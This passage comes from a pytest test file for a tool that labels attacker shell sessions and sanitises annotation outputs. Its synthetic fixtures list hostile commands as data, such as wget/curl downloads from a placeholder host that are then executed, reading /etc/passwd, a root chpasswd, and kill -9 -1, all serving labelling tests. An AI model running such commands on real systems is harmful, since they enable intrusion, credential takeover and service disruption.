    fixed = _row(proposed_labels="", proposed_status="DISAGREEMENT", review_decision="correct", reviewed_labels="Discovery|Execution")
    assert gt.validate_review_row(fixed) == [] and gt.reviewed_ground_truth(fixed) == ["Discovery", "Execution"]
    ie = _row(review_decision="correct", reviewed_labels="INSUFFICIENT_EVIDENCE")
    assert gt.validate_review_row(ie) == [] and gt.reviewed_ground_truth(ie) == []
    for d in ("ambiguous", "needs_further_review"):
        assert gt.reviewed_ground_truth(_row(review_decision=d)) is None
    bad = {
        "decision must be one of": _row(review_decision="maybe"),
        "reviewer name is required": _row(reviewer=""),
        "review_date must be": _row(review_date="9/11/26"),
        "outside the schema": _row(review_decision="correct", reviewed_labels="Recon"),
        "'correct' needs reviewed_labels": _row(review_decision="correct"),
        "cannot be combined": _row(review_decision="correct", reviewed_labels="INSUFFICIENT_EVIDENCE|Discovery"),
        "use 'correct'": _row(reviewed_labels="Execution"),
        "repeated": _row(review_decision="correct", reviewed_labels="Discovery|Discovery"),
        "raw attacker content": _row(review_notes="host 192.0.2.44 contacted"),
    }
    for needle, r in bad.items():
        assert needle in " ".join(gt.validate_review_row(r)), needle
    assert "raw attacker content" in " ".join(gt.validate_review_row(
        _row(review_notes="it ran wget -q http://example.invalid/aaaa"), ["wget -q http://example.invalid/aaaa"]))


# ---- end-to-end on a synthetic dataset: prepare, reproducibility, assemble, review ------------------------
SYN_ROWS = [
    # train (rows 0-5)
    (1, ["uname -a", "crontab -l"], ["Discovery", "Persistence"]),
    (2, ["wget http://example.invalid/a", "chmod +x a", "./a"], ["Execution"]),
    (3, ["scp -t /tmp/"], ["Harmless"]),
    (4, ["mkdir -p ~/.ssh", "crontab -l"], ["Persistence"]),
    (5, ["cat ~/.ssh/authorized_keys"], ["Discovery"]),
    (6, ["curl -O http://example.invalid/b"], ["Execution"]),
    # val (rows 6-11)
    (101, ["uname -a", "crontab -l", "chmod +x x", "./x", "reboot"], ["Discovery", "Execution", "Impact", "Persistence"]),
    (102, ["echo a;b", "reboot"], ["Impact"]),
    (103, ["scp -t /tmp/"], ["Harmless"]),
    (104, ["uname -a", "ls", "free -m", "nproc", "top", "which ls", "lscpu", "whoami", "ps", "netstat", "ifconfig",
           "crontab -l"], ["Discovery", "Persistence"]),
    (105, ["cat /etc/passwd", "uname -r"], ["Discovery"]),
    (106, ["echo 192.0.2.7", "uname -s", 'echo "root:Xk9pQ2rT7v" | chpasswd'], ["Discovery", "Persistence"]),
    # test (rows 12-16)
    (201, ["uname -a", "chmod +x y", "./y"], ["Discovery", "Execution"]),
    (202, ["scp -t /var/tmp/"], ["Harmless"]),
    (203, ["echo x;y", "kill -9 -1"], ["Impact"]),
    (204, ["free -m", "uname -m", "w"], ["Discovery"]),
    (205, ["crontab -l", "ls"], ["Persistence", "Discovery"]),
]
SYN_SPLIT = {"train": list(range(0, 6)), "val": list(range(6, 12)), "test": list(range(12, 17))}


def _prepare_synthetic(out, monkeypatch):
    pytest.importorskip("numpy")
    ds = make_ds(SYN_ROWS)
    monkeypatch.setattr(gt, "OUT", out)
    monkeypatch.setattr(gt, "PRIVATE", out / "private")
    monkeypatch.setattr(gt, "load_dataset", lambda: ds)
    monkeypatch.setattr(gt, "reconstruct_split", lambda n: {k: list(v) for k, v in SYN_SPLIT.items()})
    monkeypatch.setattr(cli, "saved_labels_match", lambda ds_, split: {"train": True, "val": True, "test": True})
    monkeypatch.setattr(cli, "ds_hashes", lambda: {"raw": "r" * 64, "decoded": "d" * 64})
    monkeypatch.setitem(gt.SAMPLING, "per_split", 3)
    out.mkdir(parents=True, exist_ok=True)
    shutil.copy(REAL_GUIDELINE, out / gt.GUIDELINE_FILE)
    cli.cmd_prepare(argparse.Namespace(out_dir=None))
    return ds


def _all_files(d):
    return {p.relative_to(d).as_posix(): p.read_bytes() for p in sorted(d.rglob("*")) if p.is_file()}


def test_prepare_outputs_exclude_ambiguous_sessions_and_keep_raw_text_private(tmp_path, monkeypatch):
    out = tmp_path / "set"
    ds = _prepare_synthetic(out, monkeypatch)
    sessions = gt.read_csv(out / "sessions.csv")
    assert Counter(s["split"] for s in sessions) == {"val": 3, "test": 3}
    assert {"102", "203"}.isdisjoint({s["session_id"] for s in sessions})       # ambiguous never sampled
    assert "101" in {s["session_id"] for s in sessions}                         # the eligible Impact session is
    sup = gt.read_csv(out / "supplementary_sessions.csv")
    assert [(s["session_id"], s["split"]) for s in sup] == [("203", "test"), ("102", "val")]
    key_map = json.loads((out / "private/key_map.json").read_text())
    assert {"102", "203"}.isdisjoint({v["session_id"] for v in key_map.values()})
    m = json.loads((out / "manifest.json").read_text())
    assert m["ambiguous_boundary_sessions_in_primary_sample"] == 0 and m["supplementary_sessions"] == ["203", "102"]
    assert m["annotation_passes_started"] is False and m["annotation_authorized"] is False
    assert m["guideline"]["approval"] == gt.GUIDELINE_APPROVAL and "NOT annotated" in m["stage"]
    assert m["guideline"]["sha256"] == gt.sha256_file(REAL_GUIDELINE)
    assert set(m["committed_files_sha256"]) == set(cli.COMMITTED)
    assert m["impact_sessions_in_primary_sample"] == {"val": 1, "test": 0}
    report = (out / "SAMPLING_REPORT.md").read_text()
    assert "1 validation and 0 TEST Impact sessions" in report and "**in the primary sample: 0**" in report
    raw = [c for r in range(len(ds["raw"])) for c in gt.split_commands(ds["raw"][r]) if c.strip()]
    for f in cli.COMMITTED + ["manifest.json"]:
        if f == gt.GUIDELINE_FILE:
            continue
        txt = (out / f).read_text()
        assert gt.sanitization_problems(txt, raw) == [], f
        assert not re.search(r"\bK\d{3}\b", txt), f                            # no opaque keys in committed files
    work = gt.read_jsonl(out / "private/work_items.jsonl")
    assert all(set(w) == gt.WORK_ITEM_KEYS for w in work) and len(work) == 6


def test_prepare_is_reproducible_byte_for_byte_except_the_timestamp(tmp_path, monkeypatch):
    a, b = tmp_path / "a", tmp_path / "b"
    _prepare_synthetic(a, monkeypatch)
    b.mkdir(); shutil.copy(REAL_GUIDELINE, b / gt.GUIDELINE_FILE)
    cli.cmd_prepare(argparse.Namespace(out_dir=str(b)))                        # also exercises --out-dir
    fa, fb = _all_files(a), _all_files(b)
    assert set(fa) == set(fb)
    for name in fa:
        if name == "manifest.json":
            ma, mb = json.loads(fa[name]), json.loads(fb[name])
            ma.pop("generated_utc"); mb.pop("generated_utc")
            assert ma == mb
        else:
            assert fa[name] == fb[name], name
    m = json.loads(fa["manifest.json"])
    for f, h in m["committed_files_sha256"].items():
        assert hashlib.sha256(fa[f]).hexdigest() == h
    for f, h in m["private_files_sha256"].items():
        assert hashlib.sha256(fa["private/" + f]).hexdigest() == h


def _write_passes(out, drop_b=()):
    work = gt.read_jsonl(out / "private/work_items.jsonl")
    pa = [make_annotation(w, evidence_for(w), "A") for w in work]
    pb = []
    for w in work:
        drop = {(i, lab) for (key, i, lab) in drop_b if key == w["item_key"]}
        pb.append(make_annotation(w, evidence_for(w, drop=drop), "B"))
    gt.write_jsonl(out / "private/pass_A.jsonl", pa)
    gt.write_jsonl(out / "private/pass_B.jsonl", pb)
    return work


def _authorize(out, monkeypatch):
    """Test-only: pretend the owner approved THESE synthetic files and authorized annotation."""
    monkeypatch.setattr(gt, "ANNOTATION_AUTHORIZED", True)
    monkeypatch.setattr(gt, "GUIDELINE_APPROVAL", {**gt.GUIDELINE_APPROVAL, "status": "approved",
                                                   "guideline_sha256": gt.sha256_file(out / gt.GUIDELINE_FILE),
                                                   "sampling_report_sha256": gt.sha256_file(out / "SAMPLING_REPORT.md")})


def _assemble(out, **kw):
    cli.cmd_assemble(argparse.Namespace(pass_a=str(out / "private/pass_A.jsonl"), pass_b=str(out / "private/pass_B.jsonl"),
                                        annotator="synthetic test passes", **kw))


def test_assemble_refuses_without_authorization_or_with_a_stale_approval(tmp_path, monkeypatch):
    out = tmp_path / "set"
    _prepare_synthetic(out, monkeypatch)
    _write_passes(out)
    assert gt.ANNOTATION_AUTHORIZED is False                                   # the repository state
    with pytest.raises(SystemExit, match="not authorized"):
        _assemble(out)
    monkeypatch.setattr(gt, "ANNOTATION_AUTHORIZED", True)
    with pytest.raises(SystemExit, match="different sampling-report SHA-256"):  # real approval != synthetic report
        _assemble(out)
    _authorize(out, monkeypatch)
    (out / gt.GUIDELINE_FILE).write_text(REAL_GUIDELINE.read_text() + "\nedited\n")
    with pytest.raises(SystemExit, match="different guideline SHA-256"):
        _assemble(out)
    assert not (out / "prefix_annotations.csv").exists()


def test_assemble_refuses_an_invalid_pass_and_commits_nothing(tmp_path, monkeypatch):
    out = tmp_path / "set"
    _prepare_synthetic(out, monkeypatch)
    _authorize(out, monkeypatch)
    work = _write_passes(out)
    pa = gt.read_jsonl(out / "private/pass_A.jsonl")
    pa[0]["prefixes"][0]["reasoning"] = "contacted 192.0.2.7"                  # unsanitized committed text
    gt.write_jsonl(out / "private/pass_A.jsonl", pa)
    with pytest.raises(SystemExit):
        _assemble(out)
    assert not (out / "prefix_annotations.csv").exists() and not (out / "prefix_annotations.jsonl").exists()
    errs = json.loads((out / "private/pass_validation_errors.json").read_text())
    assert any("raw attacker content" in e for e in errs["A"]) and "B" not in errs
    assert len(work) == 6


def test_assemble_preserves_disagreements_and_review_roundtrip(tmp_path, monkeypatch, capsys):
    out = tmp_path / "set"
    _prepare_synthetic(out, monkeypatch)
    _authorize(out, monkeypatch)
    work = gt.read_jsonl(out / "private/work_items.jsonl")
    key_map = json.loads((out / "private/key_map.json").read_text())
    target = next(w for w in work if any(c["raw"].startswith("uname") for c in w["commands"])
                  and key_map[w["item_key"]]["session_id"] != "101")
    i_uname = next(c["i"] for c in target["commands"] if c["raw"].startswith("uname"))
    _write_passes(out, drop_b=[(target["item_key"], i_uname, "Discovery")])
    _assemble(out)
    rows = gt.read_csv(out / "prefix_annotations.csv")
    full = gt.read_jsonl(out / "private/prefixes_full.jsonl")
    assert len(rows) == len(full)
    assert "cumulative_command_text" not in rows[0]
    dis = [r for r in rows if r["annotation_status"] == "DISAGREEMENT"]
    assert dis and all(r["prefix_labels"] == "" and r["disagreement_labels"] == "Discovery" for r in dis)
    for r in dis:
        assert json.loads(r["pass_a_labels"]).get("Discovery") == "confirmed"
        assert "Discovery" not in json.loads(r["pass_b_labels"])
        reasoning = json.loads(r["reasoning"])
        assert reasoning["A"] and reasoning["B"]                               # both passes' reasoning kept
    assert all(r["review_status"] == "unreviewed" and r["model_predictions_used"] == "False" for r in rows)
    priv = gt.read_csv(out / "private/prefix_annotations_full.csv")
    assert all(p["cumulative_command_text"] == f["cumulative_command_text"]
               for p, f in zip(sorted(priv, key=lambda x: x["annotation_id"]),
                               sorted(full, key=lambda x: f"{x['session_id']}:{x['prefix_length']}")))
    agreement = json.loads((out / "ai_pass_agreement.json").read_text())
    assert "not human agreement" in agreement["kind"]
    cron = {r["prefix_length"]: r for r in rows if r["session_id"] == "101"}          # uname, crontab -l, chmod, ./x, reboot
    assert cron["1"]["annotation_status"] == "LABELED" and cron["1"]["mandatory_review"] == ""
    assert cron["2"]["annotation_status"] == "SUSPICIOUS_ONLY" and cron["2"]["mandatory_review"] == gt.MANDATORY_REVIEW_CRON
    assert cron["2"]["prefix_labels"] == "Discovery|Persistence"
    assert cron["full"]["mandatory_review"] == gt.MANDATORY_REVIEW_CRON
    # review export (private, raw text) -> filled sheet -> import (committed, no raw text)
    cli.cmd_review_export(argparse.Namespace())
    sheet = gt.read_csv(out / "private/review_sheet.csv")
    assert sheet and "cumulative_command_text" in sheet[0] and all("A:" in r["evidence_mappings"] for r in sheet)
    assert any(r["mandatory_review"] == gt.MANDATORY_REVIEW_CRON for r in sheet)
    # a partial review leaves the flagged prefixes out of ground truth and reports them as pending
    partial = json.loads(json.dumps(sheet))
    for r in partial:
        if not r["mandatory_review"] and r["proposed_status"] != "DISAGREEMENT":
            r.update(review_decision="accept", reviewer="R. Reviewer", review_date="2026-11-09")
    pfile = tmp_path / "partial.csv"
    gt.write_csv(pfile, partial, list(sheet[0].keys()))
    capsys.readouterr()
    cli.cmd_review_import(argparse.Namespace(sheet=str(pfile)))
    summary = json.loads(capsys.readouterr().out)
    flagged = sum(1 for r in sheet if r["mandatory_review"])
    assert summary["mandatory_review_rows"] == flagged == summary["mandatory_review_unreviewed"] > 0
    assert all(gt.reviewed_ground_truth(r) is None for r in gt.read_csv(out / "reviewed_annotations.csv") if r["mandatory_review"])
    for r in sheet:
        if r["proposed_status"] == "DISAGREEMENT":
            r.update(review_decision="correct", reviewed_labels="Discovery")
        else:
            r.update(review_decision="accept")
        r.update(reviewer="R. Reviewer", review_date="2026-11-09", review_notes="checked against the commands")
    filled = tmp_path / "filled.csv"
    gt.write_csv(filled, sheet, list(sheet[0].keys()))
    cli.cmd_review_import(argparse.Namespace(sheet=str(filled)))
    reviewed = gt.read_csv(out / "reviewed_annotations.csv")
    assert list(reviewed[0].keys()) == gt.REVIEW_COLUMNS and len(reviewed) == len(rows)
    assert all(gt.reviewed_ground_truth(r) is not None for r in reviewed)
    corrected = [r for r in reviewed if r["proposed_status"] == "DISAGREEMENT"]
    assert all(gt.reviewed_ground_truth(r) == ["Discovery"] for r in corrected)
    # rejected imports: accepting a disagreement, editing a proposal, raw text in notes, missing rows
    def rejected(mutate):
        s = json.loads(json.dumps(sheet))
        mutate(s)
        p = tmp_path / "bad.csv"
        gt.write_csv(p, s, list(sheet[0].keys()))
        with pytest.raises(SystemExit):
            cli.cmd_review_import(argparse.Namespace(sheet=str(p)))
    d_idx = next(i for i, r in enumerate(sheet) if r["proposed_status"] == "DISAGREEMENT")
    rejected(lambda s: s[d_idx].update(review_decision="accept", reviewed_labels=""))
    rejected(lambda s: s[0].update(proposed_labels="Impact"))
    rejected(lambda s: s[0].update(review_notes="seen at 192.0.2.99"))
    rejected(lambda s: s.pop())


# ---- the committed preparation artifacts agree with each other (no dataset needed) -----------------------
needs_artifacts = pytest.mark.skipif(not (REAL_OUT / "manifest.json").exists(), reason="prefix ground-truth artifacts absent")


@needs_artifacts
def test_committed_guideline_is_v1_and_defines_confirmed_as_not_verified():
    g = REAL_GUIDELINE.read_text(encoding="utf-8")
    assert f"**Version:** {gt.GUIDELINE_VERSION} " in g and gt.GUIDELINE_VERSION == "1.0"
    assert "strongly supported by the dataset's existing labelling conventions" in g
    assert "independently verified command-level ground truth" in g
    assert "inspecting is not establishing persistence" in g                    # SSH clarification
    assert "Why a `curl` download is `suspicious` Execution" in g               # download rationale
    assert "`ftpget` keeps no label (owner decision, D-078)" in g               # ftpget: previous treatment
    assert "Cron: listing is a candidate, changing is persistence (owner decision, D-078)" in g
    assert "`scp -t` is Harmless by dataset convention only" in g
    assert gt.sanitization_problems(g) == []


@needs_artifacts
def test_committed_evidence_figures_are_quoted_in_the_guideline():
    ev = json.loads((REAL_OUT / "guideline_evidence.json").read_text())
    assert ev["cited"] == gt.cited_figures(ev)
    g = REAL_GUIDELINE.read_text(encoding="utf-8")
    missing = {k: v for k, v in ev["cited"].items() if v not in g}
    assert not missing


@needs_artifacts
def test_committed_manifest_hashes_and_stage():
    m = json.loads((REAL_OUT / "manifest.json").read_text())
    assert set(m["committed_files_sha256"]) == set(cli.COMMITTED)
    for f, h in m["committed_files_sha256"].items():
        assert gt.sha256_file(REAL_OUT / f) == h, f
    assert m["guideline"] == {"version": gt.GUIDELINE_VERSION, "sha256": gt.sha256_file(REAL_GUIDELINE),
                              "approval": gt.GUIDELINE_APPROVAL}
    assert gt.GUIDELINE_APPROVAL["status"] == "approved" and gt.approval_problems(REAL_OUT) == []  # current hashes
    assert gt.ANNOTATION_AUTHORIZED is False and m["annotation_authorized"] is False
    assert m["annotation_passes_started"] is False and m["model_predictions_used"] is False
    assert "NOT annotated" in m["stage"]
    for f in ("prefix_annotations.csv", "prefix_annotations.jsonl", "ai_pass_agreement.json", "reviewed_annotations.csv"):
        assert not (REAL_OUT / f).exists(), f"{f} exists: annotation must not have started"


@needs_artifacts
def test_committed_sample_is_60_60_with_impact_5_1_and_no_supplementary_session():
    sessions = gt.read_csv(REAL_OUT / "sessions.csv")
    sup = gt.read_csv(REAL_OUT / "supplementary_sessions.csv")
    m = json.loads((REAL_OUT / "manifest.json").read_text())
    assert Counter(s["split"] for s in sessions) == {"val": 60, "test": 60}
    assert len({s["session_id"] for s in sessions}) == 120
    assert len(sup) == 3 and {s["session_id"] for s in sup}.isdisjoint({s["session_id"] for s in sessions})
    assert all("ambiguous_boundaries" in s["exclusion_reasons"] and "Impact" in s["original_session_labels"].split("|")
               and s["primary_metrics"] == "False" and s["work_item"] == "False" for s in sup)
    imp = cli.impact_counts(sessions)
    assert imp == {"val": 5, "test": 1} == m["impact_sessions_in_primary_sample"]
    report = (REAL_OUT / "SAMPLING_REPORT.md").read_text(encoding="utf-8")
    assert "5 validation and 1 TEST Impact sessions" in report
    assert "No reliable Impact precision, recall or F1 can be claimed" in report
    assert m["ambiguous_boundary_sessions_in_primary_sample"] == 0 and "**in the primary sample: 0**" in report
    prefixes = gt.read_csv(REAL_OUT / "prefixes.csv")
    assert {p["session_id"] for p in prefixes} == {s["session_id"] for s in sessions}


@needs_artifacts
def test_committed_files_carry_no_keys_urls_or_addresses():
    for f in cli.COMMITTED + ["manifest.json"]:
        txt = (REAL_OUT / f).read_text(encoding="utf-8")
        assert gt.sanitization_problems(txt) == [], f
        if f != gt.GUIDELINE_FILE:                                             # the guideline's example uses K000
            assert not re.search(r"\bK\d{3}\b", txt), f


def test_private_annotation_material_is_git_ignored_and_committed_files_are_not():
    if shutil.which("git") is None or not (ROOT / ".git").exists():
        pytest.skip("git or the repository metadata is unavailable")
    def ignored(p):
        return subprocess.run(["git", "check-ignore", "-q", str(p)], cwd=ROOT).returncode == 0
    for f in cli.PRIVATE_FILES + cli.PRIVATE_LATER:
        assert ignored(REAL_OUT / "private" / f), f
    assert ignored(ROOT / "data/annotations/another_set/private/commands.jsonl")   # rule covers every set
    for f in cli.COMMITTED + ["manifest.json"]:
        assert not ignored(REAL_OUT / f), f


def test_labels_match_the_model_contract_and_tooling_never_imports_the_classifier():
    from ai_core.classifier.contract import LABELS
    assert gt.LABELS == tuple(LABELS)
    import ast
    for p in (ROOT / "scripts/prefix_gt").glob("*.py"):
        for node in ast.walk(ast.parse(p.read_text())):
            if isinstance(node, ast.ImportFrom):
                assert not (node.module or "").startswith("ai_core.classifier"), p.name
            if isinstance(node, ast.Import):
                assert not any(a.name.startswith("ai_core.classifier") for a in node.names), p.name
